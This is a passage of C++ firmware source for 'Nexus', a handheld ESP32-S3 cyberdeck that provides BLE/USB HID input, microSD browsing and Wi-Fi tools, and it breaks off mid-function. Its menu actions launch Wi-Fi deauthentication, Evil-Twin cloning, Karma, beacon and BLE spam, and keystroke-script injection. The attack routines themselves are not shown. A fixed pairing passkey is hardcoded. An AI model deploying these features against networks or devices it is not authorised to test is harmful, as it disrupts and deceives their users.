// Nexus - shell firmware (Cardputer / ESP32-S3). Stage 2: BLE HID live.
// Minimalist cyberdeck terminal. See STEERING.md / FEATURE.md / HARDWARE.md.
#include <M5GFX.h>
#include <freertos/FreeRTOS.h>
#include <freertos/task.h>
#include <driver/gpio.h>
#include <esp_adc/adc_oneshot.h>
#include <driver/temperature_sensor.h>
#include <driver/ledc.h>
#include <nvs_flash.h>
#include <nvs.h>
#include <esp_log.h>
#include <esp_heap_caps.h>
#include <esp_pm.h>
#include <string.h>
#include <stdio.h>
#include <stdlib.h>
#include <ctype.h>
#include <strings.h>
#include "ble_hid.h"
#include "usb_hid.h"
#include "sd_store.h"
#include "wifi_net.h"
#include "localserve.h"
#include "usb_net.h"
#include "sniffer.h"
#include "deauther.h"
#include "beacon.h"
#include "blespam.h"
#include "karma.h"
#include "ir_tx.h"
#include "oled.h"
#include "tof.h"
#include "mpu.h"
#include "tbot_link.h"
#include <math.h>

// ---------- Palette (cyberdeck terminal) ----------
static M5GFX display;
static M5Canvas canvas(&display);

static uint16_t C_BG, C_ACCENT, C_TEXT, C_DIM, C_AMBER, C_RED, C_SELBG;
static void init_palette() {
  C_BG     = display.color565(10, 14, 18);
  C_ACCENT = display.color565(0, 229, 199);
  C_TEXT   = display.color565(230, 235, 238);
  C_DIM    = display.color565(90, 100, 110);
  C_AMBER  = display.color565(255, 176, 0);
  C_RED    = display.color565(255, 70, 70);
  C_SELBG  = display.color565(20, 28, 36);
}

// ---------- Keyboard (verified scan + kmap) ----------
static const gpio_num_t SEL[3]  = {GPIO_NUM_8, GPIO_NUM_9, GPIO_NUM_11};
static const gpio_num_t ROWS[7] = {GPIO_NUM_13, GPIO_NUM_15, GPIO_NUM_3,
                                   GPIO_NUM_4, GPIO_NUM_5, GPIO_NUM_6, GPIO_NUM_7};
static const char KMAP[4][14] = {
  { '`','1','2','3','4','5','6','7','8','9','0','-','=', 0x08 },
  { 0x09,'q','w','e','r','t','y','u','i','o','p','[',']','\\' },
  { 0,0,'a','s','d','f','g','h','j','k','l',';','\'','\n' },
  { 0,0,0,'z','x','c','v','b','n','m',',','.','/',' ' }
};

static void kb_init() {
  for (int i = 0; i < 3; i++) {
    gpio_set_direction(SEL[i], GPIO_MODE_OUTPUT);
    gpio_set_level(SEL[i], 0);
  }
  for (int i = 0; i < 7; i++) {
    gpio_set_direction(ROWS[i], GPIO_MODE_INPUT);
    gpio_set_pull_mode(ROWS[i], GPIO_PULLUP_ONLY);
  }
}

// All currently-held chars; also reports whether the Aa (shift) key is down.
static int kb_scan_full(char* out, int maxn, bool* shift) {
  int n = 0;
  bool sh = false;
  for (int col = 0; col < 8; col++) {
    gpio_set_level(SEL[0], col & 1);
    gpio_set_level(SEL[1], (col >> 1) & 1);
    gpio_set_level(SEL[2], (col >> 2) & 1);
    esp_rom_delay_us(40);
    for (int i = 0; i < 7; i++) {
      if (gpio_get_level(ROWS[i]) == 0) {
        if (i == 0 && col == 1) sh = true;   // Aa key = [2][1]
        int x = 2 * i + (col > 3 ? 0 : 1);
        int y = 3 - (col > 3 ? col - 4 : col);
        if (x >= 0 && x < 14 && y >= 0 && y < 4) {
          char c = KMAP[y][x];
          if (c && n < maxn) out[n++] = c;
        }
      }
    }
  }
  if (shift) *shift = sh;
  return n;
}

// Edge-detected single key for menu navigation.
static char g_last = 0;
static bool g_ui_dirty = false;
static char kb_poll() {
  char buf[8];
  int n = kb_scan_full(buf, 8, NULL);
  char c = (n > 0) ? buf[0] : 0;
  char out = 0;
  if (c && c != g_last) out = c;
  g_last = c;
  if (out) g_ui_dirty = true;
  return out;
}

// ASCII char -> USB HID usage code (US layout).
static uint8_t ascii_usage(char c) {
  if (c >= 'a' && c <= 'z') return 4 + (c - 'a');
  if (c >= 'A' && c <= 'Z') return 4 + (c - 'A');
  if (c >= '1' && c <= '9') return 0x1E + (c - '1');
  switch (c) {
    case '0':  return 0x27;
    case ' ':  return 0x2C;
    case '\n': case '\r': return 0x28;
    case '\t': return 0x2B;
    case 0x08: return 0x2A;
    case '-':  return 0x2D;
    case '=':  return 0x2E;
    case '[':  return 0x2F;
    case ']':  return 0x30;
    case '\\': return 0x31;
    case ';':  return 0x33;
    case '\'': return 0x34;
    case '`':  return 0x35;
    case ',':  return 0x36;
    case '.':  return 0x37;
    case '/':  return 0x38;
  }
  return 0;
}

// ---------- Battery (GPIO10 = ADC1_CH9, 2:1 divider) ----------
static adc_oneshot_unit_handle_t g_adc = NULL;
static void batt_init() {
  adc_oneshot_unit_init_cfg_t ucfg = {};
  ucfg.unit_id = ADC_UNIT_1;
  if (adc_oneshot_new_unit(&ucfg, &g_adc) != ESP_OK) { g_adc = NULL; return; }
  adc_oneshot_chan_cfg_t ccfg = {};
  ccfg.atten = ADC_ATTEN_DB_12;
  ccfg.bitwidth = ADC_BITWIDTH_DEFAULT;
  adc_oneshot_config_channel(g_adc, ADC_CHANNEL_9, &ccfg);
}
static int  g_batt_pct = 0;
static bool g_batt_chg = false;
static void batt_sample() {
  if (!g_adc) return;
  long acc = 0;
  int ok = 0;
  for (int i = 0; i < 8; i++) {
    int raw = 0;
    if (adc_oneshot_read(g_adc, ADC_CHANNEL_9, &raw) == ESP_OK) { acc += raw; ok++; }
  }
  if (!ok) return;
  float vadc = (acc / (float)ok) * (3.3f / 4095.0f);
  float vbat = vadc * 2.0f;
  float pct = (vbat - 3.3f) / 0.9f * 100.0f;
  if (pct < 0) pct = 0;
  if (pct > 100) pct = 100;
  g_batt_pct = (int)(pct + 0.5f);
  g_batt_chg = (vbat > 4.15f);
}

// ---------- Radio status model (drives top-bar icons) ----------
// BLE: 0 off, 1 advertising, 2 connected.  WiFi: 0 off, else signal 1..100.
static int g_ble_state = 0;
static int g_usb_state = 0;   // 0 off, 1 waiting for host, 2 mounted
static int g_wifi_pct  = 0;   // 0 = not in use (icon hidden) until WiFi lands
#define NEXUS_PIN "123456"   // fixed pairing passkey (mirrors esp_hid_gap.c)

// ---------- Menu model ----------
enum ItemKind { KIND_SUBMENU, KIND_ACTION, KIND_TOGGLE, KIND_INFO, KIND_CYCLE };
struct Menu;
struct MenuItem {
  const char* label;
  ItemKind    kind;
  Menu*       sub;
  void      (*action)();
  bool*       flag;
  void      (*on_toggle)(bool);
  int*        ival = nullptr;
};
struct Menu {
  const char* title;
  MenuItem*   items;
  int         count;
  int         sel;
  int         top;
};

// ---------- App views ----------
enum AppView { VIEW_MENU, VIEW_MSG, VIEW_KB, VIEW_MOUSE, VIEW_PAD, VIEW_FILES,
                VIEW_FILEACT, VIEW_TEXTIN, VIEW_CONFIRM, VIEW_DUCK, VIEW_DUCKRUN, VIEW_WIFISCAN, VIEW_WIFISTAT, VIEW_HOTSPOT, VIEW_CAPPICK, VIEW_CAPTIVE, VIEW_SNIFF, VIEW_STAPICK, VIEW_DEAUTH, VIEW_BLESPAM, VIEW_BEACON, VIEW_KARMA, VIEW_IR, VIEW_SERVO, VIEW_OLED, VIEW_TOF, VIEW_MPU, VIEW_TBOT, VIEW_READER };
static AppView g_view = VIEW_MENU;
static Menu* g_anim_menu = NULL;
static TickType_t g_anim_start = 0;
static float g_anim_from = 0;

// ---------- Transport (BLE vs USB) ----------
// HID screens are shared; g_xport decides which stack a report goes to.
enum Xport { XPORT_BLE, XPORT_USB };
static Xport g_xport = XPORT_BLE;
static const char* xport_name() { return g_xport == XPORT_USB ? "USB" : "BLE"; }
static bool hid_connected() { return g_xport == XPORT_USB ? uhid_connected() : bhid_connected(); }
static void hid_key(uint8_t mod, const uint8_t keys6[6]) {
  if (g_xport == XPORT_USB) uhid_key_report(mod, keys6); else bhid_key_report(mod, keys6);
}
static void hid_mouse(uint8_t b, int8_t dx, int8_t dy, int8_t w) {
  if (g_xport == XPORT_USB) uhid_send_mouse(b, dx, dy, w); else bhid_send_mouse(b, dx, dy, w);
}
static void hid_pad(uint16_t b, int8_t x, int8_t y) {
  if (g_xport == XPORT_USB) uhid_send_gamepad(b, x, y); else bhid_send_gamepad(b, x, y);
}

static bool g_log_on  = false;
static bool g_anim_on = true;
static bool g_power_save = false;
static esp_err_t g_pm_result = ESP_OK;
static void apply_power() {
  esp_pm_config_t cfg = {};
  cfg.max_freq_mhz = 240;
  // DFS DISABLED: dropping the CPU below max while the BLE controller holds
  // a PM lock trips an esp_pm spinlock assert (crash on entering Control).
  // Light sleep is already off, so a flat 240 MHz makes PM a no-op here.
  cfg.min_freq_mhz = 240;  // was: g_power_save ? 80 : 240
  cfg.light_sleep_enable = false;  // preserve USB and keyboard wake behavior
  g_pm_result = esp_pm_configure(&cfg);
}
static int  g_temp_c   = 0;       // last die temperature, Celsius
static bool g_temp_on  = true;    // show temp in the status bar
static int  g_temp_sec = 5;       // sample interval, seconds
static int  g_blank_sec = 0;      // Reader auto-blank after N s idle; 0 = off
static temperature_sensor_handle_t g_tsens = NULL;
// --- diagnostics (shown on Settings > Temp Debug) ---
static esp_err_t g_t_ie = ESP_FAIL;   // install result
static esp_err_t g_t_ee = ESP_FAIL;   // enable result
static esp_err_t g_t_re = ESP_FAIL;   // last read result
static float     g_t_raw = -999.0f;   // last raw celsius
static int       g_t_n   = 0;         // read count
static void temp_init() {
  // Range MUST match one of the S3 sensor windows (periph table): 50..125,
  // 20..100, -10..80, -30..50, -40..20. The driver needs a single window that
  // fully contains [min,max] or install returns ESP_ERR_INVALID_ARG. The die is
  // always >20C once powered; 100 top leaves headroom for load. (The old
  // -10..110 fit no window -> that was the 0C bug.)
  temperature_sensor_config_t cfg = TEMPERATURE_SENSOR_CONFIG_DEFAULT(20, 100);
  g_t_ie = temperature_sensor_install(&cfg, &g_tsens);
  g_t_ee = (g_t_ie == ESP_OK) ? temperature_sensor_enable(g_tsens) : g_t_ie;
  if (g_t_ie == ESP_OK && g_t_ee != ESP_OK) temperature_sensor_uninstall(g_tsens);
  if (g_t_ie != ESP_OK || g_t_ee != ESP_OK) g_tsens = NULL;
  ESP_LOGW("temp", "install=%s enable=%s", esp_err_to_name(g_t_ie), esp_err_to_name(g_t_ee));
}
static void temp_sample() {
  if (!g_tsens) return;
  float t = -999.0f;
  g_t_re = temperature_sensor_get_celsius(g_tsens, &t);
  g_t_raw = t;
  g_t_n++;
  if (g_t_re == ESP_OK) g_temp_c = (int)(t + 0.5f);
  ESP_LOGD("temp", "read=%s raw=%.2f n=%d", esp_err_to_name(g_t_re), t, g_t_n);
}

static Menu* g_stack[8];
static int   g_depth = 0;
static Menu* cur() { return g_stack[g_depth]; }

static const char* g_msg_title = 0;
static const char* g_msg_body  = 0;

// per-screen state (reset on entry)
static char    g_kbbuf[40];
static int     g_kblen = 0;
static uint8_t g_last_keys[6] = {0};
static uint8_t g_last_mod = 0;
static uint8_t g_mouse_prev = 0;   // nonzero if last mouse report was nonzero
static const int8_t MOUSE_SPD[3]      = {4, 8, 16};
static const char*  MOUSE_SPD_NAME[3] = {"SLOW", "MED", "FAST"};
static int     g_mouse_spd_i  = 1;     // default MED
static bool    g_mouse_s_prev = false; // edge-detect speed key
static uint8_t g_mouse_div    = 0;     // scroll throttle counter
static uint8_t g_mouse_btn_disp = 0;   // live button state (for pills)
static int8_t  g_mouse_whl_disp = 0;   // live scroll dir (for pill)
static uint16_t g_pad_btns = 0;
static int8_t  g_pad_x = 0, g_pad_y = 0;
static bool    g_prev_exit = false;
static char    g_prev_held[8] = {0};
static int     g_prev_n = 0;

// ---------- Storage (microSD) screen state ----------
static char        g_path[256]       = "/";
static sd_entry_t* g_entries         = 0;      // heap, lazily allocated
static int         g_entry_count     = 0;
static int         g_file_sel        = 0;
static int         g_file_top        = 0;
static bool        g_entries_trunc   = false;
static bool        g_sd_ok           = false;
static char        g_sd_info_buf[200];

// ---------- Storage write-op state ----------
#define A_OPEN     1
#define A_RENAME   2
#define A_DELETE   3
#define A_NEWFILE  4
#define A_NEWDIR   5
#define TIN_RENAME  1
#define TIN_NEWFILE 2
#define TIN_NEWDIR  3
#define TIN_WIFIPASS 4
#define TIN_APSSID  5
#define TIN_APPASS  6
#define TIN_CAPNAME 7
static const char* g_act_labels[6];
static int         g_act_codes[6];
static int         g_act_n   = 0;
static int         g_act_sel = 0;
static char        g_tin[SD_NAME_MAX];
static int         g_tin_len  = 0;
static int         g_tin_mode = 0;
static char        g_rename_old[SD_NAME_MAX];
static char        g_del_name[SD_NAME_MAX];
static bool        g_del_isdir = false;

// ---------- WiFi state ----------
#define WIFI_MAX_AP 32
static wifi_ap_t*  g_aps = 0;
static int         g_ap_count = 0;
static int         g_ap_sel = 0;
static int         g_ap_top = 0;
static char        g_wifi_stat[192];
static char        g_wifi_ssel[WIFI_SSID_MAX];
static uint8_t     g_wifi_auth = 0;
static char        g_wifi_pass[64];
static bool        g_wifi_from_saved = false; // this attempt used a stored password
static char        g_ap_ssid[WIFI_SSID_MAX];
static char        g_ap_pass[64];
static bool        g_wifi_connected = false;
static int         g_wifi_inet = -1;   // -1 unknown, 0 no, 1 yes
static bool        g_serve_mode = false;  // true = this WiFi session is a LocalServe host
static bool        g_gateway_mode = false; // true = share WiFi to the USB-NCM host (NAPT)
static bool        g_remote_mode = false;  // true = WiFi web UI drives USB HID (phone -> PC)
static bool        g_display_off = false; // true = display freed+asleep for LocalServe RAM
static bool        g_evil_mode  = false;  // true = scan pick clones SSID into the open AP (Evil-Twin)
static bool        g_deauth_mode = false; // true = scan pick becomes the deauth target
// Deauth target AP + station picker state (clients discovered on the AP channel).
#define STA_SEL_MAX 32
static uint8_t     g_deauth_bssid[6];
static uint8_t     g_deauth_chan = 0;
static char        g_deauth_ssid[33] = {0};
static bool        g_sta_sel[STA_SEL_MAX] = {0}; // per-station checkbox
static bool        g_sta_all = true;             // row 0 = ALL (broadcast)
static int         g_sta_cur = 0;                // highlighted row (0 = ALL)
static int         g_sta_top = 0;
static char        g_cap_name[WIFI_SSID_MAX];
static void        wifi_scan_now();   // defined with the draw helpers

// Build a card-relative path for `name` inside the current g_path.
static void entry_rel(const char* name, char* out, size_t n) {
  size_t pl = strlen(g_path);
  if (pl && g_path[pl - 1] == '/') snprintf(out, n, "%s%s", g_path, name);
  else                             snprintf(out, n, "%s/%s", g_path, name);
}

static void open_actions();
static void do_action(int code);
static void commit_text();
static void begin_text(int mode, const char* preset);
static void cap_open_picker();
static void cap_stop();
static void cap_cleanup_sd();

// Human-readable byte count: "931", "4.3K", "12M", "7.4G".
static void fmt_size(uint64_t b, char* out, size_t n) {
  if (b < 1024ULL)              { snprintf(out, n, "%u",   (unsigned)b); return; }
  if (b < 1024ULL*1024)         { snprintf(out, n, "%.1fK", b/1024.0);          return; }
  if (b < 1024ULL*1024*1024)    { snprintf(out, n, "%.1fM", b/(1024.0*1024));   return; }
  snprintf(out, n, "%.1fG", b/(1024.0*1024*1024));
}

// Re-read g_path into g_entries; resets selection to the top.
static void files_reload() {
  g_entry_count   = 0;
  g_entries_trunc = false;
  g_file_sel      = 0;
  g_file_top      = 0;
  if (g_sd_ok && g_entries) {
    g_entry_count = sd_list(g_path, g_entries, SD_MAX_ENTRIES, &g_entries_trunc);
  }
}

static void reset_screen() {
  g_kblen = 0;
  g_kbbuf[0] = 0;
  memset(g_last_keys, 0, sizeof(g_last_keys));
  g_last_mod = 0;
  g_mouse_prev = 0;
  g_pad_btns = 0;
  g_pad_x = 0;
  g_pad_y = 0;
  g_prev_exit = false;
  g_prev_n = 0;
}

// ---------- Settings persistence ----------
static void apply_log() { esp_log_level_set("*", g_log_on ? ESP_LOG_INFO : ESP_LOG_NONE); }
static void nvs_load() {
  nvs_handle_t h;
  if (nvs_open("nexus", NVS_READONLY, &h) == ESP_OK) {
    uint8_t v = 0;
    if (nvs_get_u8(h, "log", &v) == ESP_OK) g_log_on = v;
    v = 1;
    if (nvs_get_u8(h, "anim", &v) == ESP_OK) g_anim_on = v;
    v = 0;
    if (nvs_get_u8(h, "pmsave", &v) == ESP_OK) g_power_save = v;
    v = 1;
    if (nvs_get_u8(h, "tempon", &v) == ESP_OK) g_temp_on = v;
    uint8_t ts = 5;
    if (nvs_get_u8(h, "tempsec", &ts) == ESP_OK &&
        (ts == 2 || ts == 5 || ts == 10 || ts == 30 || ts == 60)) g_temp_sec = ts;
    uint16_t bs = 0;
    if (nvs_get_u16(h, "blanksec", &bs) == ESP_OK &&
        (bs == 0 || bs == 30 || bs == 60 || bs == 120 || bs == 300)) g_blank_sec = bs;
    nvs_close(h);
  }
  apply_log();
}
static void nvs_save() {
  nvs_handle_t h;
  if (nvs_open("nexus", NVS_READWRITE, &h) == ESP_OK) {
    nvs_set_u8(h, "log", g_log_on ? 1 : 0);
    nvs_set_u8(h, "anim", g_anim_on ? 1 : 0);
    nvs_set_u8(h, "pmsave", g_power_save ? 1 : 0);
    nvs_set_u8(h, "tempon", g_temp_on ? 1 : 0);
    nvs_set_u8(h, "tempsec", (uint8_t)g_temp_sec);
    nvs_set_u16(h, "blanksec", (uint16_t)g_blank_sec);
    nvs_commit(h);
    nvs_close(h);
  }
}

// ---------- Saved WiFi credentials (NVS blob) ----------
// SSIDs can be 32 chars but NVS keys max out at 15, so all credentials live in
// one blob under namespace "wificreds". Most-recently-saved networks are kept;
// the oldest is evicted past WIFI_CRED_MAX. A stored password that fails to
// connect is auto-forgotten (see do_wifi_connect) so a changed key re-prompts.
#define WIFI_CRED_MAX 16
struct WifiCred { char ssid[WIFI_SSID_MAX]; char pass[64]; };
static WifiCred s_cred_scratch[WIFI_CRED_MAX];  // UI task is single-threaded

static int wifi_cred_load_all(void) {
  nvs_handle_t h; int n = 0;
  if (nvs_open("wificreds", NVS_READONLY, &h) == ESP_OK) {
    size_t sz = 0;
    if (nvs_get_blob(h, "list", NULL, &sz) == ESP_OK && sz >= sizeof(WifiCred)) {
      int cnt = (int)(sz / sizeof(WifiCred));
      if (cnt > WIFI_CRED_MAX) cnt = WIFI_CRED_MAX;
      size_t rsz = (size_t)cnt * sizeof(WifiCred);
      if (nvs_get_blob(h, "list", s_cred_scratch, &rsz) == ESP_OK) n = cnt;
    }
    nvs_close(h);
  }
  return n;
}
static void wifi_cred_store_all(int n) {
  nvs_handle_t h;
  if (nvs_open("wificreds", NVS_READWRITE, &h) == ESP_OK) {
    if (n <= 0) nvs_erase_key(h, "list");
    else nvs_set_blob(h, "list", s_cred_scratch, (size_t)n * sizeof(WifiCred));
    nvs_commit(h);
    nvs_close(h);
  }
}
static bool wifi_cred_get(const char* ssid, char* pass, int cap) {
  int n = wifi_cred_load_all();
  for (int i = 0; i < n; i++) {
    if (strcmp(s_cred_scratch[i].ssid, ssid) == 0) {
      strncpy(pass, s_cred_scratch[i].pass, cap - 1); pass[cap - 1] = 0;
      return true;
    }
  }
  return false;
}
static void wifi_cred_save(const char* ssid, const char* pass) {
  if (!ssid[0] || !pass[0]) return;          // only secured networks we joined
  int n = wifi_cred_load_all();
  int idx = -1;
  for (int i = 0; i < n; i++) if (strcmp(s_cred_scratch[i].ssid, ssid) == 0) { idx = i; break; }
  if (idx < 0) {
    if (n < WIFI_CRED_MAX) { idx = n++; }
    else { memmove(&s_cred_scratch[0], &s_cred_scratch[1], (WIFI_CRED_MAX - 1) * sizeof(WifiCred)); idx = WIFI_CRED_MAX - 1; }
  }
  strncpy(s_cred_scratch[idx].ssid, ssid, sizeof(s_cred_scratch[idx].ssid) - 1);
  s_cred_scratch[idx].ssid[sizeof(s_cred_scratch[idx].ssid) - 1] = 0;
  strncpy(s_cred_scratch[idx].pass, pass, sizeof(s_cred_scratch[idx].pass) - 1);
  s_cred_scratch[idx].pass[sizeof(s_cred_scratch[idx].pass) - 1] = 0;
  wifi_cred_store_all(n);
}
static void wifi_cred_forget(const char* ssid) {
  int n = wifi_cred_load_all();
  int idx = -1;
  for (int i = 0; i < n; i++) if (strcmp(s_cred_scratch[i].ssid, ssid) == 0) { idx = i; break; }
  if (idx < 0) return;
  for (int i = idx; i < n - 1; i++) s_cred_scratch[i] = s_cred_scratch[i + 1];
  wifi_cred_store_all(n - 1);
}
static void wifi_cred_forget_all(void) { wifi_cred_store_all(0); }
static void on_log_toggle(bool v)  { apply_log(); nvs_save(); }
static void on_anim_toggle(bool v) { nvs_save(); }
static void on_power_toggle(bool v) {
  apply_power();
  if (g_pm_result != ESP_OK) g_power_save = false;
  nvs_save();
}
static void on_temp_toggle(bool v) { nvs_save(); }
static void act_temp_rate() {
  static const int steps[] = { 2, 5, 10, 30, 60 };
  int n = sizeof(steps) / sizeof(steps[0]);
  int i = 0; for (; i < n; i++) if (steps[i] == g_temp_sec) break;
  i = (i + 1 >= n) ? 0 : i + 1;
  g_temp_sec = steps[i];
  nvs_save();
}
static void act_screen_off() {
  static const int steps[] = { 0, 30, 60, 120, 300 };
  int n = sizeof(steps) / sizeof(steps[0]);
  int i = 0; for (; i < n; i++) if (steps[i] == g_blank_sec) break;
  if (i >= n) i = 0;
  i = (i + 1 >= n) ? 0 : i + 1;
  g_blank_sec = steps[i];
  nvs_save();
}

// ---------- Actions ----------
// ---------- Reader (auto-scroll remote for comics/webtoons) ----------
// Drives the connected host's scroll so long vertical reads advance hands-
// free. WHEEL mode = mouse wheel (browsers, webtoon apps, RecyclerView-based
// readers like Mihon); KEY mode = taps Down/Up arrow (readers that page on
// arrow keys). Works over whichever transport g_xport selects (BLE or USB).
static bool g_rd_auto     = false;  // hands-free scrolling active
static int  g_rd_mode     = 0;      // 0 = WHEEL, 1 = KEY (arrow taps)
static int  g_rd_speed_i  = 3;      // index into RD_PERIOD (higher = faster)
static float g_rd_acc     = 0;      // fractional scroll accumulator (notches)
static bool g_rd_key_held = false;  // a KEY-mode arrow is down, release next tick
// notches per 16ms tick (~62.5Hz): spread evenly => smooth. idx3 ~= 12/s.
static const float RD_RATE[8]    = { 0.04f, 0.08f, 0.13f, 0.20f, 0.30f, 0.45f, 0.65f, 1.00f };
static const char* RD_SPDNAME[8] = { "1","2","3","4","5","6","7","8" };
// Reader battery-saver: blank the backlight + panel while hands-free scrolling
// keeps running over BLE/USB. Pure power change -- the 16 ms scroll tick and all
// scroll logic are untouched, so scrolling is identical whether lit or dark.
static bool     g_rd_blank    = false;  // display currently blanked
static uint8_t  g_brightness  = 160;    // active backlight level (restore on wake)
static uint32_t g_rd_last_act = 0;      // tick of last Reader keypress (idle timer)

static void show_msg(const char* t, const char* b) { g_msg_title = t; g_msg_body = b; g_view = VIEW_MSG; g_ui_dirty = true; }
static void act_ble_kb()  { g_xport = XPORT_BLE; reset_screen(); g_view = VIEW_KB; }
static void act_ble_ms()  { g_xport = XPORT_BLE; reset_screen(); g_view = VIEW_MOUSE; }
static void act_ble_gp()  { g_xport = XPORT_BLE; reset_screen(); g_view = VIEW_PAD; }
static void act_usb_kb()  { g_xport = XPORT_USB; reset_screen(); g_view = VIEW_KB; }
static void act_usb_ms()  { g_xport = XPORT_USB; reset_screen(); g_view = VIEW_MOUSE; }
static void act_usb_gp()  { g_xport = XPORT_USB; reset_screen(); g_view = VIEW_PAD; }
static void act_ble_reader() { g_xport = XPORT_BLE; reset_screen(); g_rd_auto = false; g_rd_key_held = false; g_rd_blank = false; g_rd_last_act = xTaskGetTickCount(); g_view = VIEW_READER; g_ui_dirty = true; }
static void act_usb_reader() { g_xport = XPORT_USB; reset_screen(); g_rd_auto = false; g_rd_key_held = false; g_rd_blank = false; g_rd_last_act = xTaskGetTickCount(); g_view = VIEW_READER; g_ui_dirty = true; }

static void duck_open(Xport xp);   // defined below (mount SD + start radio + list /duck)
static void act_ble_duck() { duck_open(XPORT_BLE); }
static void act_usb_duck() { duck_open(XPORT_USB); }

static char g_info_buf[96];
static void act_forget() {
  if (bhid_forget_bonds())
    show_msg("FORGET BONDS", "Bonds cleared.\nRe-pair from the host.");
  else
    show_msg("FORGET BONDS", "Open Control first\nto enable BLE.");
}
static void act_info() {
  uint8_t m[6];
  if (bhid_mac(m)) {
    snprintf(g_info_buf, sizeof(g_info_buf),
      "name  Nexus\nmac   %02X:%02X:%02X:%02X:%02X:%02X\nstate %s",
      m[5], m[4], m[3], m[2], m[1], m[0],
      bhid_connected() ? "connected" : (bhid_active() ? "advertising" : "idle"));
  } else {
    snprintf(g_info_buf, sizeof(g_info_buf), "name  Nexus\nmac   (BLE off)\nstate off");
  }
  g_msg_title = "BLE INFO";
  g_msg_body  = g_info_buf;
  g_view      = VIEW_MSG;
}
static void act_about()   { show_msg("ABOUT", "NEXUS\nBLE + USB HID\nCardputer ESP32-S3\nnexus // cyberdeck"); }
static char g_heap_info[128];
static void act_memory_info() {
  snprintf(g_heap_info, sizeof(g_heap_info),
           "free  %u KB\nlargest %u KB\nlow   %u KB\nstack %u bytes",
           (unsigned)(heap_caps_get_free_size(MALLOC_CAP_8BIT) / 1024),
           (unsigned)(heap_caps_get_largest_free_block(MALLOC_CAP_8BIT) / 1024),
           (unsigned)(heap_caps_get_minimum_free_size(MALLOC_CAP_8BIT) / 1024),
           (unsigned)uxTaskGetStackHighWaterMark(NULL));
  show_msg("MEMORY", g_heap_info);
}
static char g_tdbg[160];
static void act_temp_debug() {
  snprintf(g_tdbg, sizeof(g_tdbg),
           "install: %s\nenable: %s\nread: %s\nraw: %.2f C\nreads: %d\nshown: %d C",
           esp_err_to_name(g_t_ie), esp_err_to_name(g_t_ee),
           esp_err_to_name(g_t_re), (double)g_t_raw, g_t_n, g_temp_c);
  show_msg("TEMP DEBUG", g_tdbg);
}

// ---------- Storage actions ----------
static void act_browse() {
  if (!g_sd_ok || !g_entries) { show_msg("STORAGE", "No card.\nInsert microSD\nand pick Refresh."); return; }
  strcpy(g_path, "/");
  files_reload();
  g_view = VIEW_FILES;
}
static void act_card_info() {
  if (!g_sd_ok) { show_msg("CARD INFO", "No card mounted.\nPick Refresh after\ninserting a card."); return; }
  char name[32] = {0}; uint64_t cardb = 0, totb = 0, freb = 0;
  sd_info(name, sizeof(name), &cardb, &totb, &freb);
  char cs[16], ts[16], fs[16];
  fmt_size(cardb, cs, sizeof(cs));
  fmt_size(totb,  ts, sizeof(ts));
  fmt_size(freb,  fs, sizeof(fs));
  snprintf(g_sd_info_buf, sizeof(g_sd_info_buf),
           "card  %s\nsize  %s\nfs    FAT (%s)\nfree  %s", name, cs, ts, fs);
  show_msg("CARD INFO", g_sd_info_buf);
}
static void act_refresh() {
  sd_unmount();
  g_sd_ok = sd_mount();
  if (g_sd_ok && !g_entries)
    g_entries = (sd_entry_t*)malloc(sizeof(sd_entry_t) * SD_MAX_ENTRIES);
  if (g_sd_ok && !g_entries) { sd_unmount(); g_sd_ok = false; }
  if (g_sd_ok && g_view == VIEW_FILES) files_reload();
  show_msg("STORAGE", g_sd_ok ? "Card remounted." : "No card found.");
}

// ---------- WiFi actions ----------
static void act_wifi_scan() {
  if (!wifi_net_running() || !g_aps) {
    show_msg("WIFI", "WiFi not ready.\nLeave and re-enter\nthe WiFi menu.");
    return;
  }
  g_serve_mode = false;   // plain scan, not a LocalServe session
  g_evil_mode  = false;
  g_view = VIEW_WIFISCAN;
  wifi_scan_now();
}
static void act_wifi_heap() {
  size_t h = wifi_net_free_heap();
  snprintf(g_wifi_stat, sizeof(g_wifi_stat),
    "free heap\n%u bytes\n%u KB\nwifi %s",
    (unsigned)h, (unsigned)(h / 1024), wifi_net_running() ? "running" : "off");
  show_msg("HEAP", g_wifi_stat);
}
static void act_hotspot() {
  if (!wifi_net_running()) { show_msg("HOTSPOT", "WiFi not ready."); return; }
  begin_text(TIN_APSSID, "Nexus-AP");
}
static void act_eviltwin() {
  if (!wifi_net_running() || !g_aps) {
    show_msg("EVIL-TWIN", "WiFi not ready.\nLeave and re-enter\nthe WiFi menu.");
    return;
  }
  // Scan, then the picked network's SSID becomes the open AP name.
  g_serve_mode = false;
  g_evil_mode  = true;
  g_view = VIEW_WIFISCAN;
  wifi_scan_now();
}
static void act_deauth() {
  if (!wifi_net_running() || !g_aps) {
    show_msg("DEAUTH", "WiFi not ready.\nLeave and re-enter\nthe WiFi menu.");
    return;
  }
  // Scan, then the picked network becomes the deauth target.
  g_serve_mode  = false;
  g_evil_mode   = false;
  g_deauth_mode = true;
  g_view = VIEW_WIFISCAN;
  wifi_scan_now();
}
static void act_beacon() {
  if (!wifi_net_running()) {
    show_msg("BEACON", "WiFi not ready.\nLeave and re-enter\nthe WiFi menu.");
    return;
  }
  if (!beacon_start()) { show_msg("BEACON", "Beacon start\nfailed."); return; }
  g_view = VIEW_BEACON;
}
static void act_blespam() {
  if (!blespam_start(BLESPAM_ALL)) { show_msg("BLE SPAM", "BLE spam start\nfailed."); return; }
  g_view = VIEW_BLESPAM;
}
static void act_karma() {
  if (!wifi_net_running()) {
    show_msg("KARMA", "WiFi not ready.\nLeave and re-enter\nthe WiFi menu.");
    return;
  }
  if (!karma_start()) { show_msg("KARMA", "Karma start\nfailed."); return; }
  g_view = VIEW_KARMA;
}
static int  g_ir_mode      = 0;   // 0 = blast sweep, 1 = find-my-tv
static int  g_ir_find_cur  = 0;   // next code to send in find mode
static int  g_ir_find_last = -1;  // last code actually sent (the one to save)
static char g_ir_msg[48];

static int ir_mytv_load() {
  nvs_handle_t h; int32_t v = -1;
  if (nvs_open("nexus", NVS_READONLY, &h) == ESP_OK) {
    if (nvs_get_i32(h, "irtv", &v) != ESP_OK) v = -1;
    nvs_close(h);
  }
  return (int)v;
}
static void ir_mytv_store(int idx) {
  nvs_handle_t h;
  if (nvs_open("nexus", NVS_READWRITE, &h) == ESP_OK) {
    nvs_set_i32(h, "irtv", (int32_t)idx);
    nvs_commit(h);
    nvs_close(h);
  }
}

static void act_ir_blast() {
  if (!ir_blast_start()) { show_msg("IR", "IR start failed\n(RMT busy?)."); return; }
  g_ir_mode = 0;
  g_view = VIEW_IR;
}
static void act_ir_find() {
